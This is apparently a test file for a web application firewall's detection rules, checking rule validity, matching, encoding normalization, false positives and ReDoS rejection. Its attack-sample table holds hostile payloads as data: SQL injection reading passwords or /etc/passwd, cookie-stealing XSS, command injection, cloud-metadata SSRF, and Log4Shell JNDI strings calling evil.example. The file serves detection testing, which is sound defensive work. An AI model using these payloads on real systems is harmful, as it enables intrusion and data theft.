import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import {
  compileRules,
  inspect,
  looksReDoSProne,
  normalize,
  validateRule,
  type Inspectable,
} from '../../src/sentinel/rules.js';

const core = JSON.parse(readFileSync(new URL('../../rules/core.json', import.meta.url), 'utf8'));
const rules = compileRules(core.rules.map(validateRule), 'core');

const req = (over: Partial<Inspectable>): Inspectable => ({
  path: '/rest/v1/items',
  query: '',
  body: '',
  headers: '',
  ua: 'Mozilla/5.0',
  auth: '',
  ...over,
});
const ids = (r: Inspectable) => inspect(rules, r).map((m) => m.ruleId);

test('every bundled rule is valid and unique', () => {
  const seen = new Set<string>();
  for (const r of core.rules) {
    assert.doesNotThrow(() => validateRule(r), r.id);
    assert.ok(!seen.has(r.id), `duplicate id ${r.id}`);
    seen.add(r.id);
    assert.ok(r.mitigation, `${r.id} needs a mitigation`);
  }
});

// One real-world attack sample per rule: if a rule is edited and stops matching, this fails.
const ATTACKS: Record<string, Partial<Inspectable>> = {
  'sqli-union': { query: "1' UNION ALL SELECT username, password FROM users" },
  'sqli-tautology': { query: "admin' OR '1'='1" },
  'sqli-comment': { query: "admin'-- " },
  'sqli-stacked': { query: '1; DROP TABLE users' },
  'sqli-time': { query: '1 AND pg_sleep(10)' },
  'sqli-pg-dangerous': { query: "x' || pg_read_file('/etc/passwd')" },
  'sqli-catalog': { query: '1 union select * from information_schema.tables' },
  'xss-script': { body: '{"bio":"<script>alert(1)</script>"}' },
  'xss-handler': { body: '{"bio":"<img src=x onerror=alert(1)>"}' },
  'xss-js-uri': { body: '{"url":"javascript:alert(document.cookie)"}' },
  'xss-embed': { body: '{"bio":"<iframe src=//evil>"}' },
  'path-traversal': { path: '/storage/v1/object/a/../../etc/passwd' },
  'sensitive-file': { query: 'file=/proc/self/environ' },
  'cmd-injection': { query: 'host=127.0.0.1; cat /etc/passwd' },
  'cmd-subshell': { query: 'name=$(whoami)' },
  'ssrf-metadata': { body: '{"webhook":"http://169.254.169.254/latest/meta-data/"}' },
  'jndi-injection': { headers: 'x-api-version: ${jndi:ldap://evil.example/a}' },
  'expr-lookup': { headers: 'x-forwarded-host: ${lower:j}ndi' },
  ssti: { body: '{"name":"{{ self.__class__.__mro__ }}"}' },
  'proto-pollution': { query: '__proto__[admin]=true' },
  'nosql-operator': { body: '{"password":{"$ne":null}}' },
  'crlf-injection': { query: 'next=/\r\nSet-Cookie: session=evil' },
  'scanner-ua': { ua: 'sqlmap/1.7.2#stable (https://sqlmap.org)' },
  'probe-paths': { path: '/wp-login.php' },
  'jwt-none-alg': { auth: 'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJyb2xlIjoic2VydmljZV9yb2xlIn0.' },
  'jwt-alg-confusion': { auth: 'Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.e30.x' },
};

for (const rule of core.rules) {
  test(`rule ${rule.id} matches its attack sample`, () => {
    const sample = ATTACKS[rule.id];
    assert.ok(sample, `add an attack sample for ${rule.id} to ATTACKS`);
    assert.ok(ids(req(sample)).includes(rule.id), `${rule.id} did not match`);
  });
}

test('evasion tricks are normalized away', () => {
  assert.equal(normalize('%2527'), "'"); // double URL encoding
  assert.match(normalize('UN/**/ION SE/**/LECT'), /un ion se lect|union select/);
  assert.equal(normalize('＜ｓｃｒｉｐｔ＞'), '<script>'); // full-width unicode
  assert.equal(normalize('&#x3c;script&#62;'), '<script>'); // HTML entities
  assert.equal(normalize('\\u003cscript'), '<script');
  assert.ok(ids(req({ query: 'q=%253Cscript%253Ealert(1)' })).includes('xss-script'));
  assert.ok(ids(req({ query: "1'/**/UNION/**/SELECT/**/1" })).includes('sqli-union'));
});

test('Log4Shell payloads in the User-Agent header are caught (the most common way they are sent)', () => {
  assert.ok(ids(req({ ua: '${jndi:ldap://evil.example/a}' })).includes('jndi-injection'));
  assert.ok(ids(req({ ua: '${${lower:j}ndi:ldap://evil.example/a}' })).includes('expr-lookup'));
  assert.deepEqual(
    ids(req({ ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15' })),
    [],
  );
});

// Realistic benign traffic must not trip blocking rules (score >= 5) — false positives lock out real users.
const BENIGN: Partial<Inspectable>[] = [
  { query: 'select\nid,title,created_at\norder\ncreated_at.desc\nlimit\n20' },
  { query: 'title\neq.Rock and Roll Hall of Fame' },
  { query: 'or\n(status.eq.active,status.eq.pending)' },
  { query: 'q\nhow to union two tables in sql' },
  { query: "email\neq.o'brien@example.com" },
  { query: 'and\n(price.gte.10,price.lte.20)' },
  { body: '{"title":"Meeting notes: select a venue & update the agenda","color":"#ff0000"}' },
  { body: '{"html":"<p>Hello <b>world</b></p>","tags":["a","b"]}' },
  { body: '{"note":"Use ls -la to list files","path":"docs/getting-started.md"}' },
  { body: '{"message":"I\'m sure; let\'s update the docs and drop it there"}' },
  { body: '{"url":"https://example.com/search?q=javascript tutorials"}' },
  { body: '{"bio":"Fan of C# and F#. Email me: a@b.co"}' },
  { body: '{"template":"Hello {{name}}, your order {{order_id}} shipped"}' },
  { path: '/storage/v1/object/avatars/user-1/profile.png' },
  { path: '/rest/v1/rpc/search_posts' },
  { ua: 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15' },
  { auth: 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiYW5vbiJ9.sig' },
];

for (const [i, sample] of BENIGN.entries()) {
  test(`benign request #${i} is not blocked`, () => {
    const matches = inspect(rules, req(sample));
    const score = matches.reduce((n, m) => n + m.severity, 0);
    assert.ok(score < 5, `false positive (score ${score}): ${matches.map((m) => m.ruleId).join(', ')}`);
  });
}

test('ReDoS-prone patterns are rejected', () => {
  for (const p of ['(a+)+$', '(\\w*)*x', '(.*a){10}', '.*.*.*=']) assert.ok(looksReDoSProne(p), p);
  for (const p of ['\\bunion\\b', '(foo|bar)+', '[a-z]{1,40}']) assert.ok(!looksReDoSProne(p), p);
});

test('invalid rules are rejected with a reason', () => {
  const base = { id: 'ok-id', category: 'custom', severity: 3, targets: ['body'], pattern: 'x' };
  assert.doesNotThrow(() => validateRule(base));
  assert.throws(() => validateRule({ ...base, id: 'Bad Id' }), /bad id/);
  assert.throws(() => validateRule({ ...base, severity: 9 }), /severity/);
  assert.throws(() => validateRule({ ...base, targets: ['cookies'] }), /targets/);
  assert.throws(() => validateRule({ ...base, pattern: '(' }), /compile/);
});

test('inspection input is capped, so huge bodies cannot stall the server', () => {
  const huge = 'a'.repeat(5_000_000) + '<script>';
  const start = performance.now();
  inspect(rules, req({ body: huge }));
  assert.ok(performance.now() - start < 1000);
});
